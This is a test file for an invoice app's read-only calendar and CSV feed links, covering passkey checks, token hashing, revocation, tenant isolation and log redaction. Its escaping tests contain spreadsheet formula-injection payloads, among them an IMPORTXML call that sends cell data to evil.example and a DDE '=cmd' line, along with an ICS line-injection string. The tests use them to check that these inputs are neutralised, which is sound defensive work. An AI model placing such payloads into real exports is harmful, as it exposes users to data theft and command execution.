// The read-only links for a calendar and a spreadsheet (cloud/src/feeds.ts, feedFiles.ts; migration 0081). It holds:
// only a signed-in owner with a fresh passkey assertion makes or stops one, and every owner is told; the address is
// shown once and its token kept as a hash only; a guessed, revoked or wrong-kind token and a closed company get one and
// the same 404; the links of an owner who is deactivated, demoted or erased stop with their access; one company's link never shows another's invoices; no account number or document leaves; a supplier's
// name starts no formula and no calendar line of its own; the token is in no log line; 10,000 invoices stay bounded.
import { createHash } from "node:crypto";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { csvCell, CALENDAR_MAX, dueCalendar, fold, invoicesCsv, moneyWords, SHEET_MAX, type FeedInvoice } from "../cloud/src/feedFiles.js";
import { FEED_MISSES_PER_MINUTE, FEED_PER_LINK_PER_HOUR, makeFeed } from "../cloud/src/feeds.js";
import { redact } from "../cloud/src/log.js";
import { deactivatePerson } from "../cloud/src/people.js";
import { exportTenant } from "../cloud/src/privacy.js";
import { addPerson, ORIGIN, stepUpHeaders, testCloud, type TestCloud, type TestTenant } from "./support/cloud.js";

let c: TestCloud, t: TestTenant, other: TestTenant;
beforeEach(async () => { c = testCloud(); t = await c.tenant("northwind"); other = await c.tenant("southwind"); await c.env.sql.run("UPDATE tenants SET language = 'en'"); });
afterEach(() => { c.close(); vi.restoreAllMocks(); });

const pass = (ms: number) => { c.clock.now = new Date(c.clock.now.getTime() + ms); };
const invoice = (id: string, o: Partial<FeedInvoice & { body: Record<string, unknown> }> = {}, tenant = t.id) => c.env.sql.run(
  "INSERT INTO invoices (tenant_id, id, vendor, invoice_no, due_date, currency, total, status, doc_sha256, received_at, updated_at, version, body_json, body_sha256) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
  [tenant, id, o.vendor ?? "Bergtex Textil GmbH", o.invoice_no ?? `INV-${id}`, o.due_date ?? "2026-11-20", o.currency ?? "EUR", o.total ?? "1234.50", o.status ?? "ready", "d".repeat(64), "2026-11-01T00:00:00Z", o.updated_at ?? "2026-11-02T10:00:00.000Z", o.version ?? 1, JSON.stringify({ iban: "DE89370400440532013000", review_note: "SECRET-NOTE", ...(o.body ?? {}) }), "b".repeat(64)]);
const up = (who = t) => stepUpHeaders(c, who.session, who.ownerPasskey);
const make = async (kind: string, more: Record<string, unknown> = {}, who = t) => c.req("POST", "/v1/feeds", { key: who.session, headers: await up(who), body: { kind, ...more } });
const pathOf = (r: { json: Record<string, unknown> }) => new URL(r.json.url as string).pathname;
const get = async (path: string, method = "GET", headers: Record<string, string> = {}) => { const res = await c.fetch(`${ORIGIN}${path}`, { method, headers }); return { status: res.status, text: await res.text(), headers: res.headers }; };
const unfold = (ics: string) => ics.replace(/\r\n /g, "").split("\r\n");
const of = (o: Partial<FeedInvoice>): FeedInvoice => ({ id: "AP-1", vendor: "Bergtex", invoice_no: "1", due_date: "2026-11-20", currency: "EUR", total: "10.00", status: "ready", updated_at: "2026-11-02T10:00:00.000Z", version: 1, doc_kind: null, ...o });
const CAL = { tenantId: "t_abcdef", origin: ORIGIN, lang: "en" as const, withNames: true, testMoney: true, now: new Date("2026-11-08T12:00:00Z"), more: 0 };

describe("making and stopping a link", () => {
  it("is a signed-in owner's with a fresh passkey assertion: a key, a stale sign-in and another role are refused", async () => {
    expect((await c.req("POST", "/v1/feeds", { key: t.key, body: { kind: "sheet" } })).status).toBe(403);
    // The sign-in of a moment ago does not count.
    expect((await c.req("POST", "/v1/feeds", { key: t.session, body: { kind: "sheet" } })).json).toMatchObject({ code: "step_up_required" });
    // Another company's step-up neither.
    expect((await c.req("POST", "/v1/feeds", { key: t.session, headers: await up(other), body: { kind: "sheet" } })).json).toMatchObject({ code: "step_up_required" });
    for (const body of [{}, { kind: "everything" }, { kind: "sheet", tenant: other.id }]) expect((await c.req("POST", "/v1/feeds", { key: t.session, headers: await up(), body })).status).toBe(400);
    expect((await c.env.sql.first<{ n: number }>("SELECT COUNT(*) AS n FROM feed_links"))!.n).toBe(0);
    const made = await make("sheet");
    expect(made.status).toBe(201);
    const id = made.json.id as string;
    expect((await c.req("DELETE", `/v1/feeds/${id}`, { key: t.key })).status).toBe(403);
    expect((await c.req("DELETE", `/v1/feeds/${id}`, { key: t.session })).json).toMatchObject({ code: "step_up_required" });
    expect((await c.req("DELETE", `/v1/feeds/${id}`, { key: other.session, headers: await up(other) })).status).toBe(404);
    expect((await get(pathOf(made))).status).toBe(200);
  });

  it("a signed-in person who is no owner makes none", async () => {
    await c.env.sql.run("UPDATE users SET role = 'viewer' WHERE id = ?", [t.owner]);
    const r = await c.req("POST", "/v1/feeds", { key: t.session, headers: await up().catch(() => ({})), body: { kind: "sheet" } });
    expect([401, 403]).toContain(r.status);
    expect((await c.env.sql.first<{ n: number }>("SELECT COUNT(*) AS n FROM feed_links"))!.n).toBe(0);
  });

  it("shows the address once and keeps a hash only; every owner is told; it is no part of the export", async () => {
    const hooks: string[] = [];
    c.env.outbound = async (_u, i) => { hooks.push(String(i.body)); return new Response("ok"); };
    await c.req("POST", "/v1/webhook", { key: t.key, body: { url: "https://hooks.example/x" } });
    const made = await make("calendar");
    const token = pathOf(made).split("/")[3]!;
    expect(token).toMatch(/^pcfl_[A-Za-z0-9_-]{43}$/);
    expect(Buffer.from(token.slice(5), "base64url")).toHaveLength(32);
    const row = await c.env.sql.first<Record<string, unknown>>("SELECT * FROM feed_links WHERE tenant_id = ?", [t.id]);
    expect(row).toMatchObject({ token_sha256: createHash("sha256").update(token).digest("hex"), with_names: 0, created_by: t.owner });
    const list = await c.req("GET", "/v1/feeds", { key: t.session });
    expect(list.json.links).toMatchObject([{ id: made.json.id, kind: "calendar", with_names: false, last_used_at: null, revoked_at: null }]);
    const events = await c.req("GET", "/v1/security/events", { key: t.session });
    expect(JSON.stringify(events.json)).toContain("feed_link.created");
    expect(hooks.some((b) => b.includes("security.feed_link_created"))).toBe(true);
    const everything = [JSON.stringify(row), JSON.stringify(list.json), JSON.stringify(events.json), hooks.join(), JSON.stringify(await exportTenant(c.env.sql, t.id))];
    for (const s of everything) expect(s).not.toContain(token);
    expect(everything[4]).not.toContain(row!.token_sha256 as string);
  });

  it("at most three live ones of a kind, also when two are asked for at once", async () => {
    await make("sheet"); await make("sheet");
    const h = await up(), ask = () => c.req("POST", "/v1/feeds", { key: t.session, headers: h, body: { kind: "sheet" } });
    expect((await Promise.all([ask(), ask()])).map((r) => r.status).sort()).toEqual([201, 409]);
    expect((await make("calendar")).status).toBe(201);
    expect((await make("sheet", {}, other)).status).toBe(201);
  });
});

describe("a link's maker loses their access", () => {
  // A second owner, Sam, makes links; the first owner stays.
  const second = async (): Promise<TestTenant> => { const p = await addPerson(c, "northwind", t.session, "owner", "Sam Example"); return { ...t, owner: p.id, session: p.session, ownerPasskey: p.passkey }; };
  const flows = {
    deactivated: (id: string) => ["POST", `/v1/users/${id}/deactivate`, {}] as const,
    role_changed: (id: string) => ["POST", `/v1/users/${id}/role`, { role: "viewer" }] as const,
    erased: (id: string) => ["POST", `/v1/users/${id}/erase`, {}] as const,
  };
  it.each(Object.keys(flows) as (keyof typeof flows)[])("%s: their links answer 404 at once, the other links stay, it is written down and the owners are told", async (how) => {
    const hooks: string[] = [];
    c.env.outbound = async (_u, i) => { hooks.push(String(i.body)); return new Response("ok"); };
    await c.req("POST", "/v1/webhook", { key: t.key, body: { url: "https://hooks.example/x" } });
    const sam = await second();
    const gone = [await make("sheet", {}, sam), await make("calendar", {}, sam)], kept = [await make("sheet"), await make("sheet", {}, other)];
    for (const l of [...gone, ...kept]) expect((await get(pathOf(l))).status).toBe(200);
    const [method, path, body] = flows[how](sam.owner);
    const done = await c.req(method, path, { key: t.session, headers: await up(), body });
    expect([done.status, done.json]).toEqual([200, expect.objectContaining({ links_stopped: 2 })]);
    for (const l of gone) expect((await get(pathOf(l))).status).toBe(404);
    for (const l of kept) expect((await get(pathOf(l))).status).toBe(200);
    const events = await c.env.sql.all<{ tenant_id: string; actor: string; detail_json: string }>("SELECT * FROM security_events WHERE kind = 'feed_link.revoked'");
    expect(events.map((e) => [e.tenant_id, JSON.parse(e.detail_json)])).toEqual([[t.id, { person: sam.owner, reason: how, links: 2 }]]);
    expect(hooks.filter((b) => b.includes("security.feed_link_revoked"))).toHaveLength(1);
  });

  it("nobody who made no link raises such an event, and an owner whose access just ended leaves no new link", async () => {
    const sam = await second();
    await deactivatePerson(c.env.sql, { tenantId: t.id, userId: sam.owner, by: t.owner, caller: { kind: "session", principal: t.owner }, now: c.clock.now });
    expect((await c.env.sql.first<{ n: number }>("SELECT COUNT(*) AS n FROM security_events WHERE kind = 'feed_link.revoked'"))!.n).toBe(0);
    // The request that was under way when the deactivation landed: the write itself looks again.
    await expect(makeFeed(c.env.sql, { kind: "session", role: "owner", tenantId: t.id, principal: sam.owner, user: sam.owner } as never, { kind: "sheet" }, ORIGIN, c.clock.now)).rejects.toThrow(/still has access/);
    expect((await c.env.sql.first<{ n: number }>("SELECT COUNT(*) AS n FROM feed_links"))!.n).toBe(0);
  });
});

describe("what does not answer", () => {
  it("a guess, a stopped link, the other kind of file and a closed company: one and the same 404", async () => {
    await invoice("AP-1");
    const sheet = pathOf(await make("sheet")), stopped = await make("sheet"), closed = pathOf(await make("calendar", {}, other));
    expect((await c.req("DELETE", `/v1/feeds/${stopped.json.id as string}`, { key: t.session, headers: await up() })).json).toEqual({ stopped: true });
    await c.env.sql.run("UPDATE tenants SET closed_at = ? WHERE id = ?", [c.clock.now.toISOString(), other.id]);
    const guess = `pcfl_${"A".repeat(43)}`;
    const said = await Promise.all([`/v1/feeds/${guess}/invoices.csv`, "/v1/feeds/x/invoices.csv", pathOf(stopped), sheet.replace("invoices.csv", "due.ics"), closed].map((p) => get(p)));
    const shape = (r: typeof said[number]) => JSON.stringify([r.status, r.text, [...r.headers].filter(([k]) => k !== "x-request-id").sort()]);
    expect(said[0]).toMatchObject({ status: 404, text: "not found\n" });
    expect(new Set(said.map(shape)).size).toBe(1);
    expect((await get(sheet)).status).toBe(200);
  });

  it("another method: 405; a token is no key for any other route", async () => {
    const p = pathOf(await make("sheet")), token = p.split("/")[3]!;
    for (const m of ["POST", "PUT", "DELETE"]) expect((await get(p, m, { origin: ORIGIN })).status, m).toBe(405);
    for (const r of ["/v1/invoices", "/v1/invoices.csv", "/v1/me"]) expect((await c.req("GET", r, { key: token })).status, r).toBe(401);
  });

  it("many wrong tokens from one address are turned away, and one link is read so often an hour", async () => {
    const from = { "cf-connecting-ip": "203.0.113.9" };
    for (let i = 0; i < FEED_MISSES_PER_MINUTE; i++) expect((await get("/v1/feeds/x/due.ics", "GET", from)).status).toBe(404);
    expect((await get("/v1/feeds/x/due.ics", "GET", from)).status).toBe(429);
    const p = pathOf(await make("sheet"));
    await c.env.sql.run("UPDATE rate_hits SET count = 0");
    let last = 0;
    for (let i = 0; i <= FEED_PER_LINK_PER_HOUR; i++) last = (await get(p)).status;
    expect(last).toBe(429);
  });

  it("a company that closes loses its links", async () => {
    const p = pathOf(await make("sheet"));
    const slug = "northwind";
    const r = await c.req("POST", "/v1/close", { key: t.session, headers: await up(), body: { confirm: slug } });
    expect(r.status).toBe(200);
    expect((await get(p)).status).toBe(404);
    expect((await c.env.sql.first<{ n: number }>("SELECT COUNT(*) AS n FROM feed_links WHERE tenant_id = ?", [t.id]))!.n).toBe(0);
  });
});

describe("the spreadsheet's file", () => {
  it("lists this company's invoices and nothing else: no account number, no note, no other company", async () => {
    await invoice("AP-1"); await invoice("AP-2", { status: "paid", due_date: "2026-10-01", total: "7.05" });
    await invoice("AP-9", { vendor: "Someone Else BV" }, other.id);
    const p = pathOf(await make("sheet")), r = await get(p);
    expect(r.text).toBe("invoice_number,supplier,amount,currency,due_day,status\r\nINV-AP-1,Bergtex Textil GmbH,1234.50,EUR,2026-11-20,ready\r\nINV-AP-2,Bergtex Textil GmbH,7.05,EUR,2026-10-01,paid\r\n");
    expect(Object.fromEntries(["content-type", "cache-control", "referrer-policy", "x-robots-tag"].map((h) => [h, r.headers.get(h)]))).toEqual({ "content-type": "text/csv; charset=utf-8", "cache-control": "private, no-store", "referrer-policy": "no-referrer", "x-robots-tag": "noindex, nofollow, noarchive" });
    const head = await get(p, "HEAD");
    expect(head).toMatchObject({ status: 200, text: "" });
    expect(head.headers.get("content-type")).toBe("text/csv; charset=utf-8");
    expect((await c.req("GET", "/v1/feeds", { key: t.session })).json.links).toMatchObject([{ last_used_at: c.clock.now.toISOString() }]);
  });

  it("starts no formula, whatever a supplier calls itself", () => {
    for (const bad of ['=IMPORTXML("https://evil.example/?"&A1,"//a")', "+1+1", "-2+3", "@SUM(A1)", "＝1+1", "\t=1", "\r=1"]) {
      const cell = csvCell(bad);
      expect(cell.replace(/^"/, "").startsWith("'"), bad).toBe(true);
    }
    expect(csvCell("-12.50")).toBe("-12.50");
    const csv = invoicesCsv([of({ vendor: '=HYPERLINK("https://evil.example","x")\r\nAP-2,Evil,1.00,EUR,2026-01-01,paid', invoice_no: "\u0000=cmd|' /C calc'!A0" })], false);
    expect(csv.split("\r\n")).toHaveLength(3);
    expect(csv).toContain("'=cmd|");
    expect(csv).toContain(`"'=HYPERLINK(""https://evil.example"",""x"") AP-2,Evil`);
  });

  it("10,000 invoices and more: bounded, and it says so", async () => {
    await c.env.sql.run(`WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM n WHERE i < ?) INSERT INTO invoices (tenant_id, id, vendor, invoice_no, due_date, currency, total, status, doc_sha256, received_at, updated_at, version, body_json, body_sha256)
      SELECT ?, 'AP-' || i, 'Supplier ' || i, 'N' || i, date('2026-11-08', '+' || (i % 300) || ' days'), 'EUR', '10.00', 'ready', 'd', '2026-11-01T00:00:00Z', '2026-11-01T00:00:00Z', 1, '{}', 'b' FROM n`, [SHEET_MAX + 7, t.id]);
    const csv = (await get(pathOf(await make("sheet")))).text.trimEnd().split("\r\n");
    expect(csv).toHaveLength(SHEET_MAX + 2);
    expect(csv.at(-1)).toContain("the rest are in Purser");
    const ics = await get(pathOf(await make("calendar")));
    expect(ics.text.match(/BEGIN:VEVENT/g)).toHaveLength(CALENDAR_MAX + 1);
    expect(unfold(ics.text)).toContain(`SUMMARY:[TEST MONEY] ${SHEET_MAX + 7 - CALENDAR_MAX} more invoices are due\\; see Purser`);
    // Nearest to today first.
    expect(ics.text).toContain("DTSTART;VALUE=DATE:20261108");
    expect(ics.text).not.toContain("DTSTART;VALUE=DATE:20270601");
  });
});

describe("the same list with a key", () => {
  const readKey = async (who = t, scopes = ["read"]) => (await c.req("POST", "/v1/keys", { key: who.session, headers: await up(who), body: { name: "excel", scopes, expires_in_days: 30 } })).json.api_key as string;
  it("takes a read key as Bearer, or as the password of Basic authentication on this one address", async () => {
    await invoice("AP-1");
    const key = await readKey(), basic = (u: string, p: string) => ({ authorization: `Basic ${Buffer.from(`${u}:${p}`).toString("base64")}` });
    const bearer = await get("/v1/invoices.csv", "GET", { authorization: `Bearer ${key}` });
    expect(bearer).toMatchObject({ status: 200 });
    expect(bearer.text).toContain("INV-AP-1");
    expect((await get("/v1/invoices.csv", "GET", basic("purser", key))).text).toBe(bearer.text);
    expect((await get("/v1/invoices", "GET", basic("purser", key))).status).toBe(401);
    expect((await get("/v1/invoices.csv", "GET", basic("purser", t.session))).status).toBe(401);
    expect((await get("/v1/invoices.csv", "GET", basic("purser", `${key}x`))).status).toBe(401);
    expect((await get("/v1/invoices.csv")).status).toBe(401);
  });
  it("refuses a key without the read scope, a stopped key, and shows another company's key its own list only", async () => {
    await invoice("AP-1");
    expect((await c.req("GET", "/v1/invoices.csv", { key: await readKey(t, ["sync"]) })).status).toBe(403);
    expect((await get("/v1/invoices.csv", "GET", { authorization: `Bearer ${await readKey(other)}` })).text).toBe("invoice_number,supplier,amount,currency,due_day,status\r\n");
    const key = await readKey();
    await c.env.sql.run("UPDATE api_keys SET revoked_at = ? WHERE tenant_id = ?", [c.clock.now.toISOString(), t.id]);
    expect((await get("/v1/invoices.csv", "GET", { authorization: `Basic ${Buffer.from(`x:${key}`).toString("base64")}` })).status).toBe(401);
  });
});

describe("the calendar", () => {
  it("has one all-day event per open invoice, without the supplier's name unless the owner chose it", async () => {
    await invoice("AP-1"); await invoice("AP-2", { body: { doc_kind: "credit_note" } }); await invoice("AP-3", { status: "needs_review", due_date: "2026-12-01" });
    await invoice("AP-9", { vendor: "Someone Else BV" }, other.id);
    const plain = await get(pathOf(await make("calendar")));
    expect(plain.headers.get("content-type")).toBe("text/calendar; charset=utf-8");
    expect(plain.text).not.toMatch(/Bergtex|Someone|INV-|DE89|SECRET-NOTE|t_[A-Za-z0-9]{6}|northwind/);
    const l = unfold(plain.text);
    expect(l.filter((x) => x === "BEGIN:VEVENT")).toHaveLength(2);
    expect(l).toEqual(expect.arrayContaining(["SUMMARY:[TEST MONEY] EUR 1\\,234.50 to pay", "DTSTART;VALUE=DATE:20261120", "DTEND;VALUE=DATE:20261121", `URL:${ORIGIN}/#/invoices/AP-1`, "STATUS:CONFIRMED", "STATUS:TENTATIVE", "SEQUENCE:0"]));
    const named = await get(pathOf(await make("calendar", { with_names: true })));
    expect(unfold(named.text)).toContain("SUMMARY:[TEST MONEY] EUR 1\\,234.50 to pay: Bergtex Textil GmbH");
    // The company's own language.
    await c.env.sql.run("UPDATE tenants SET language = 'nl' WHERE id = ?", [t.id]);
    expect(unfold((await get(pathOf(await make("calendar")))).text)).toContain("SUMMARY:[TEST MONEY] EUR 1.234\\,50 te betalen");
  });

  it("keeps an invoice's UID; a new due day raises its SEQUENCE; a paid one is cancelled and leaves after 30 days", async () => {
    await invoice("AP-1");
    const p = pathOf(await make("calendar"));
    const field = (ics: string, k: string) => unfold(ics).find((x) => x.startsWith(k))!;
    const before = (await get(p)).text;
    await c.env.sql.run("UPDATE invoices SET due_date = '2026-12-05', version = 2 WHERE tenant_id = ?", [t.id]);
    const moved = (await get(p)).text;
    expect(field(moved, "UID:")).toBe(field(before, "UID:"));
    expect(field(moved, "UID:")).toMatch(/^UID:[0-9a-f]{32}@purser$/);
    expect(field(moved, "SEQUENCE:")).toBe("SEQUENCE:1");
    expect(field(moved, "DTSTART")).toBe("DTSTART;VALUE=DATE:20261205");
    await c.env.sql.run("UPDATE invoices SET status = 'paid', version = 3, updated_at = ? WHERE tenant_id = ?", [c.clock.now.toISOString(), t.id]);
    expect(field((await get(p)).text, "STATUS:")).toBe("STATUS:CANCELLED");
    pass(32 * 86_400_000);
    const later = (await get(p)).text;
    expect(later).not.toContain("BEGIN:VEVENT");
    // With nothing due it still holds a component, as RFC 5545 asks.
    expect(later).toContain("BEGIN:VTIMEZONE");
  });

  it("a name with line breaks and a calendar of its own stays one line of text", () => {
    const evil = "Evil\r\nEND:VEVENT\r\nBEGIN:VEVENT\r\nSUMMARY:Pay NL00EVIL\u2028ATTACH:https://evil.example\nX;Y,Z\\";
    const ics = dueCalendar([of({ vendor: evil })], CAL);
    const l = unfold(ics);
    expect(l.filter((x) => x === "BEGIN:VEVENT")).toHaveLength(1);
    expect(l.filter((x) => /^(ATTACH|SUMMARY:Pay|X;)/.test(x))).toEqual([]);
    expect(l.find((x) => x.startsWith("SUMMARY:"))).toBe("SUMMARY:[TEST MONEY] EUR 10.00 to pay: Evil END:VEVENT BEGIN:VEVENT SUMMARY:Pay NL00EVIL ATTACH:https://evil.example X\\;Y\\,Z\\\\");
  });

  it("ends every line in CRLF and folds at 75 octets, never inside a character", () => {
    const ics = dueCalendar([of({ vendor: "Ünïcödé 株式会社 🧵 ".repeat(9) })], CAL);
    expect(ics.endsWith("END:VCALENDAR\r\n")).toBe(true);
    expect(ics.replace(/\r\n/g, "")).not.toMatch(/[\r\n]/);
    for (const x of ics.split("\r\n")) expect(Buffer.byteLength(x)).toBeLessThanOrEqual(75);
    expect(ics).not.toContain("\ufffd");
    expect(fold("a".repeat(75))).toBe("a".repeat(75));
    expect(fold("a".repeat(76))).toBe(`${"a".repeat(75)}\r\n a`);
  });

  it("leaves out an invoice whose day or amount does not read, and writes money in both languages", () => {
    expect(dueCalendar([of({ due_date: "2026-02-31" }), of({ due_date: "20261120\r\nX:1" }), of({ total: "10\r\nX:1" })], CAL)).not.toContain("BEGIN:VEVENT");
    expect(moneyWords("EUR", "1234567.5", "en")).toBe("EUR 1,234,567.50");
    expect(moneyWords("EUR", "1234567.5", "nl")).toBe("EUR 1.234.567,50");
    expect(moneyWords("JPY", "12", "en")).toBe("JPY 12.00");
  });
});

describe("the token and the logs", () => {
  it("is in no log line of a request, an error or a refusal, nor in the platform's own counts", async () => {
    const lines: string[] = [];
    for (const k of ["log", "warn", "error"] as const) vi.spyOn(console, k).mockImplementation((x: unknown) => { lines.push(String(x)); });
    const p = pathOf(await make("sheet")), token = p.split("/")[3]!;
    await get(p); await get(p.replace("invoices.csv", "due.ics")); await get(p, "HEAD"); await get(p, "POST", { origin: ORIGIN }); await get(`${p}/more`);
    // The read fails with the address in its words.
    const all = c.env.sql.all.bind(c.env.sql);
    c.env.sql.all = (async (q: string, x?: never) => { if (/FROM invoices/.test(q)) throw new Error(`failed at ${p}`); return all(q, x); }) as typeof c.env.sql.all;
    const failed = await get(p);
    expect(failed.status).toBe(500);
    expect(failed.text).not.toContain(token);
    c.env.sql.all = all;
    expect(lines.length).toBeGreaterThan(5);
    expect(lines.join("\n")).toContain("/v1/feeds/{token}/invoices.csv");
    expect(lines.join("\n")).not.toContain(token.slice(5));
    expect(redact(`GET /v1/feeds/${token}/due.ics`)).toBe("GET /v1/feeds/[redacted]/due.ics");
    const names = (await c.env.sql.all<{ name: string }>("SELECT name FROM sqlite_master WHERE type = 'table'")).map((r) => r.name);
    for (const n of names) expect(JSON.stringify(await c.env.sql.all(`SELECT * FROM ${n}`)), n).not.toContain(token);
  });
});
